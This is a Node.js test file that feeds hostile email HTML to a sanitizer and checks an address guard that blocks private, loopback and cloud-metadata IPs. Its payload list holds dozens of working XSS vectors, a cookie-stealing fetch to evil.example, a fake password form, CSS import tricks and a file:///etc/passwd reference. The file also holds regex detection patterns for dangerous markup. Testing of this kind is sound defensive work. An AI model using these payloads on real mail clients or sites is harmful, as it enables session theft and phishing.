// node --test test/inbox-html.test.js   Hostile email against the HTML cleaning (src/inbox/html.js) and the address guard
// (src/inbox/netguard.js). Every sample is made up; nothing here touches a network.
import test from 'node:test';
import assert from 'node:assert/strict';
import { cleanBody, cleanCss, safePage, pageOf, textOf, textToHtml, overLimits, HTML_LIMITS } from '../src/inbox/html.js';
import { isBlockedAddress, resolvePublic, parseV6 } from '../src/inbox/netguard.js';

const body = (html, o) => cleanBody(html, o).body;
const page = (html, o) => safePage(html, o).html;
// what must never be in a cleaned page, whatever the input
const NEVER = [/<script/i, /<iframe/i, /<object/i, /<embed/i, /<form/i, /<input/i, /<button/i, /<link/i, /<meta(?! (charset|http-equiv="Content-Security-Policy"|name="referrer"))/i,
  /<base(?! target="_blank">)/i, /<svg/i, /<math/i, /\son[a-z]+\s*=/i, /javascript:/i, /vbscript:/i, /srcset/i, /@import/i, /expression\s*\(/i, /behavior\s*:/i, /-moz-binding/i];
// an address of the attacker's host anywhere a browser would load or open it
const LOADS = /(?:src|href|background|poster|action|data|ping)\s*=\s*["']?[^"'>]*evil\.example|url\(\s*["']?[^)]*evil\.example/i;
const clean = (html, loads = true) => { for (const re of loads ? [...NEVER, LOADS] : NEVER) assert.ok(!re.test(html), `${re} in ${html.slice(-400)}`); };

const HOSTILE = [
  '<script>fetch("https://evil.example/"+document.cookie)</script><p>hi</p>',
  '<img src=x onerror="location=\'https://evil.example\'">',
  '<body onload="alert(1)"><div onclick="alert(1)" ONMOUSEOVER=alert(1)>x</div></body>',
  '<a href="javascript:alert(1)">a</a><a href="JaVaScRiPt:alert(1)">b</a><a href="java\tscript:alert(1)">c</a><a href=" javascript:alert(1)">d</a><a href="vbscript:msgbox(1)">e</a>',
  '<a href="data:text/html,<script>alert(1)</script>">x</a>',
  '<iframe src="https://evil.example"></iframe><iframe srcdoc="<script>alert(1)</script>"></iframe>',
  '<object data="https://evil.example/x.swf"></object><embed src="https://evil.example/x.swf">',
  '<form action="https://evil.example/steal"><input name="password"><button>Sign in</button></form>',
  '<link rel="stylesheet" href="https://evil.example/x.css"><meta http-equiv="refresh" content="0;url=https://evil.example"><base href="https://evil.example/">',
  '<svg onload="alert(1)"><script>alert(1)</script><a xlink:href="javascript:alert(1)">x</a></svg><math><mi xlink:href="javascript:alert(1)">x</mi></math>',
  '<img src="https://evil.example/pixel.gif" width="1" height="1"><img src="https://evil.example/p2.gif" style="display:none"><img src="//evil.example/p3.gif" style="width:0px;height:1px">',
  '<img src="https://evil.example/big.png"><img srcset="https://evil.example/a.png 1x, https://evil.example/b.png 2x" src="data:image/png;base64,AAAA">',
  '<img src="\\\\evil.example\\a.png"><img src="//evil.example/a.png"><img src=" https://evil.example/a.png"><img src="ht\ntps://evil.example/a.png">',
  '<table background="https://evil.example/bg.png"><tr><td background="//evil.example/bg2.png">x</td></tr></table><video poster="https://evil.example/p.png"></video>',
  '<div style="background:url(https://evil.example/a.png)">x</div><div style="background:URL( \'//evil.example/b.png\' )">y</div>',
  '<div style="background:u\\72l(https://evil.example/a.png)">x</div><div style="background:\\75\\72\\6c(https://evil.example/b.png)">y</div>',
  '<style>@import url("https://evil.example/x.css"); @import "https://evil.example/y.css"; p{background:url(https://evil.example/z.png)}</style><p>x</p>',
  '<style>@im\\port "https://evil.example/x.css"; a{background:u\\rl(//evil.example/x)}</style>',
  '<style>p{width:expression(alert(1));behavior:url(https://evil.example/x.htc);-moz-binding:url(https://evil.example/x.xml)}</style>',
  '<style></style><script>alert(1)</script><style>x</style>',
  '<style><!-- p{color:red} --></style><style>a{}</style ><script>alert(1)</script>',
  '<sTyLe>p{}</STYLE><ScRiPt>alert(1)</sCrIpT>',
  '<style>p{}</style\n><img src=x onerror=alert(1)>',
  '<style>unclosed <img src=x onerror=alert(1)><script>alert(1)</script>',
  '<p style="</style><script>alert(1)</script>">x</p>',
  '<noscript><p title="</noscript><img src=x onerror=alert(1)>"></noscript>',
  '<textarea></textarea><script>alert(1)</script><title></title><script>alert(1)</script>',
  '<template><script>alert(1)</script></template><xmp><script>alert(1)</script></xmp>',
  '<a href="https://ok.example" target="_top" rel="opener" ping="https://evil.example/ping">x</a>',
  '<img src="/admin/secret.png"><img src="file:///etc/passwd"><img src="blob:https://evil.example/1"><img src="data:image/svg+xml;base64,PHN2ZyBvbmxvYWQ9YWxlcnQoMSk+">',
  '<img src="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">',
  '<div><div><p><b><i><u><span><a href="https://ok.example">deep</a></span></u></i></b></p></div></div><script>alert(1)</script>',
  '<<script>script>alert(1)<</script>/script>',
  '<img src="x" onerror=alert(1)//<p>',
  '<p>text</p><!-- <script>alert(1)</script> --><![CDATA[<script>alert(1)</script>]]>',
  '<a href="https://ok.example" style="position:fixed;top:0;left:0;width:100%;height:100%;background:url(https://evil.example/cover.png)">click</a>',
  '<isindex action="javascript:alert(1)" type=image><keygen autofocus onfocus=alert(1)><marquee onstart=alert(1)>x</marquee>',
  '<details open ontoggle=alert(1)><summary>x</summary></details><audio src="https://evil.example/a.mp3" autoplay></audio><video src="https://evil.example/v.mp4"></video>',
];

test('hostile email: nothing that runs, loads or submits is left, in the body or in the page', () => {
  for (const html of HOSTILE) {
    clean(page(html));
    // with pictures asked for, an https picture may load; everything else stays out, and nothing but a picture loads
    const withPics = page(html, { images: true });
    clean(withPics, false);
    assert.ok(!/(?:href|action|data|ping|background|poster)\s*=\s*["']?[^"'>]*evil\.example/i.test(withPics), withPics.slice(-300));
    assert.ok(!/(?:src\s*=|url\()\s*["']?(?!https:\/\/)[^"')>]*evil\.example/i.test(withPics), withPics.slice(-300));
    clean(page(`${html}${html}<p>after</p>`));
  }
  assert.ok(HOSTILE.length >= 38);
});

test('remote pictures: blocked and counted by default, in every place they hide; https only when asked for', () => {
  const html = '<img src="https://cdn.example/a.png"><img src="http://cdn.example/b.png"><img src="//cdn.example/c.png"><div style="background:url(https://cdn.example/d.png)">x</div>'
    + '<style>p{background:url("https://cdn.example/e.png")}</style><img src="data:image/png;base64,AAAA"><img src="cid:one">';
  const off = cleanBody(html, { inline: new Map([['one', 'data:image/gif;base64,BBBB']]) });
  assert.equal(off.blocked, 5);
  assert.ok(!off.body.includes('cdn.example') && !off.css.includes('cdn.example'));
  assert.ok(off.body.includes('data:image/png;base64,AAAA') && off.body.includes('data:image/gif;base64,BBBB'));
  const on = cleanBody(html, { images: true });
  assert.equal(on.blocked, 2, 'plain http and "//" pictures stay blocked');
  assert.ok(on.body.includes('src="https://cdn.example/a.png"') && on.body.includes('url(https://cdn.example/d.png)') && on.css.includes('https://cdn.example/e.png'));
  assert.ok(!on.body.includes('http://cdn.example') && !on.body.includes('"//cdn.example'));
  assert.ok(!on.body.includes('cid:'), 'a content id with no picture behind it is a blank');
  assert.ok(pageOf('', { images: false }).includes("img-src data:;"));
  assert.ok(pageOf('', { images: true }).includes("img-src data: https:;"));
});

test('ordinary mail keeps its layout: tables, colours, the style block (moved into the page head), links in a new tab', () => {
  const html = '<html><head><style>.btn{background:#9B1C2E;color:#fff}</style></head><body><table width="600" cellpadding="0" bgcolor="#ffffff"><tr><td align="center" style="padding:20px;color:#1c1a17">'
    + '<h1>Hello</h1><p class="lead">Line<br>two</p><a class="btn" href="https://example.org/apply?x=1&amp;y=2">Apply</a><a href="mailto:team@example.org">write</a><blockquote>quoted</blockquote></td></tr></table></body></html>';
  const p = page(html);
  for (const keep of ['<table width="600" cellpadding="0" bgcolor="#ffffff">', '<td align="center" style="padding:20px;color:#1c1a17">', '<h1>Hello</h1>', '<p class="lead">Line<br />two</p>',
    'href="https://example.org/apply?x=1&amp;y=2" target="_blank" rel="noopener noreferrer"', 'href="mailto:team@example.org"', '<blockquote>quoted</blockquote>', '<style>.btn{background:#9B1C2E;color:#fff}\n</style></head>']) {
    assert.ok(p.includes(keep), keep);
  }
  assert.equal(cleanBody(html).blocked, 0);
  assert.ok(!body(html).includes('<style'), 'no style element inside the body');
});

test('the mail\'s own CSS cannot close the style element or bring markup into the page', () => {
  const p = page('<style>p{color:red}</style><style>x{}</style><style>a::after{content:"</style><script>alert(1)</script>"}</style><p>t</p>');
  clean(p);
  assert.equal((p.match(/<\/style>/g) || []).length, 2, 'the page base style and the one mail style, nothing else');
  const [css] = cleanCss('a{b:c} </style><img src=x onerror=alert(1)>', false);
  assert.ok(css.includes('</style>'), 'cleanCss alone is not the guard');
  assert.ok(!cleanBody('<style>a{b:c} </style><img src=x onerror=alert(1)>').css.includes('<'));
});

test('limits: too large or too many tags is not cleaned at all; the cleaning stays fast on input built to be slow', () => {
  assert.equal(cleanBody('x'.repeat(HTML_LIMITS.bytes + 1)), null);
  assert.equal(cleanBody('<b>'.repeat(HTML_LIMITS.tags + 1)), null);
  assert.equal(overLimits(42), true);
  assert.equal(safePage('<i>'.repeat(HTML_LIMITS.tags + 1)), null);
  const slow = [
    '</p '.repeat(125_000),
    '<br'.repeat(80_000),
    '<div>'.repeat(20_000),
    `<a href="${' '.repeat(400_000)}">x</a>`,
    `<div style="${'url( '.repeat(80_000)}">x</div>`,
    `<style>${'@import'.repeat(60_000)}</style>`,
    `<style>${'url('.repeat(100_000)}</style>`,
    `<p>${'&'.repeat(400_000)}</p>`,
    `<img src="${'\t'.repeat(300_000)}x">`,
    `<div style="${'expression '.repeat(40_000)}">x</div>`,
    `${'<style'.repeat(50_000)}`,
    `<!--${'-'.repeat(400_000)}`,
  ];
  const t = Date.now();
  for (const s of slow) { cleanBody(s); textOf(s); }
  assert.ok(Date.now() - t < 4000, `took ${Date.now() - t} ms`);
});

test('textOf and textToHtml: tags out, entities decoded, scripts and styles gone; typed text is escaped', () => {
  assert.equal(textOf('<style>p{}</style><p>Hello&nbsp;there &amp; <b>you</b> &#x1F600; &#65; &bogus;</p><script>x</script><div>Second<br>line</div>'), 'Hello there & you 😀 A &bogus;\nSecond\nline');
  assert.equal(textOf('<p>a</p>'.repeat(10), 5), 'a\na\na');
  assert.equal(textOf(null), '');
  assert.equal(textToHtml('a <b> & "c"\r\nnext'), 'a &lt;b&gt; &amp; &quot;c&quot;<br>next');
});

test('links: only full web, mail and phone addresses stay; a relative one would open a page of the admin app itself', () => {
  const b = body('<a href="/admin/delete?x=1">a</a><a href="?logout=1">b</a><a href="\\\\evil.example/x">c</a><a href="https:evil.example">d</a><a href="#top">e</a>'
    + '<a href="https://ok.example/x">f</a><a href="mailto:a@example.com">g</a><a href="tel:+911234">h</a><a href=" HTTPS://OK.example">i</a>');
  assert.equal((b.match(/href=/g) || []).length, 4);
  for (const gone of ['/admin', 'logout', 'evil.example', '#top']) assert.ok(!b.includes(gone), gone);
});

test('CSS image-set is switched off like url(); a forward keeps cid pictures the caller mapped, and only those', () => {
  const c = cleanBody('<p style="background-image:image-set(\'https://t.example/x.png\' 1x)">x</p><style>p{background:-webkit-image-set("https://t.example/y.png" 1x)}</style>');
  assert.ok(!/image-set\s*\(/i.test(c.body + c.css));
  const f = body('<img src="cid:one"><img src="cid:two">', { inline: new Map([['one', 'cid:one']]) });
  assert.ok(f.includes('src="cid:one"') && !f.includes('cid:two'));
});

// ---------- the address guard ----------

test('netguard: private, loopback, link-local, metadata and odd addresses are blocked; public ones pass', () => {
  for (const ip of ['10.0.0.1', '127.0.0.1', '169.254.169.254', '172.16.5.4', '192.168.1.1', '100.64.0.1', '0.0.0.0', '224.0.0.1', '255.255.255.255', '198.18.0.1',
    '::', '::1', 'fe80::1', 'fc00::1', 'fd12:3456::1', 'ff02::1', '::ffff:127.0.0.1', '::ffff:10.0.0.1', '::ffff:0:192.168.0.1', '64:ff9b::a00:1', '2002:7f00:1::', '2001:db8::1',
    '2001:0:1::', 'fe80::1%eth0', '', 'localhost', '1.2.3', '999.1.1.1', null, undefined, 42]) {
    assert.equal(isBlockedAddress(ip), true, String(ip));
  }
  for (const ip of ['93.184.216.34', '8.8.8.8', '2606:4700:4700::1111', '::ffff:8.8.8.8', '2a02:4780:a::1']) assert.equal(isBlockedAddress(ip), false, ip);
  assert.deepEqual(parseV6('::ffff:1.2.3.4'), [0, 0, 0, 0, 0, 0xffff, 0x0102, 0x0304]);
  assert.equal(parseV6('1.2.3.4'), null);
});

test('netguard: one private address among public ones refuses the whole name; IPv4 is preferred; a slow or failed lookup is EDNS', async () => {
  assert.deepEqual(await resolvePublic('imap.hostinger.com', async () => [{ address: '2a02:4780:a::1', family: 6 }, { address: '93.184.216.34', family: 4 }]),
    { address: '93.184.216.34', family: 4, servername: 'imap.hostinger.com' });
  await assert.rejects(resolvePublic('imap.hostinger.com', async () => [{ address: '93.184.216.34', family: 4 }, { address: '10.0.0.5', family: 4 }]), { code: 'EBLOCKED' });
  await assert.rejects(resolvePublic('imap.hostinger.com', async () => [{ address: '::1', family: 6 }]), { code: 'EBLOCKED' });
  await assert.rejects(resolvePublic('imap.hostinger.com', async () => []), { code: 'EDNS' });
  await assert.rejects(resolvePublic('imap.hostinger.com', async () => { throw new Error('ENOTFOUND'); }), { code: 'EDNS' });
  await assert.rejects(resolvePublic('imap.hostinger.com', () => new Promise(() => {}), 20), { code: 'EDNS' });
});
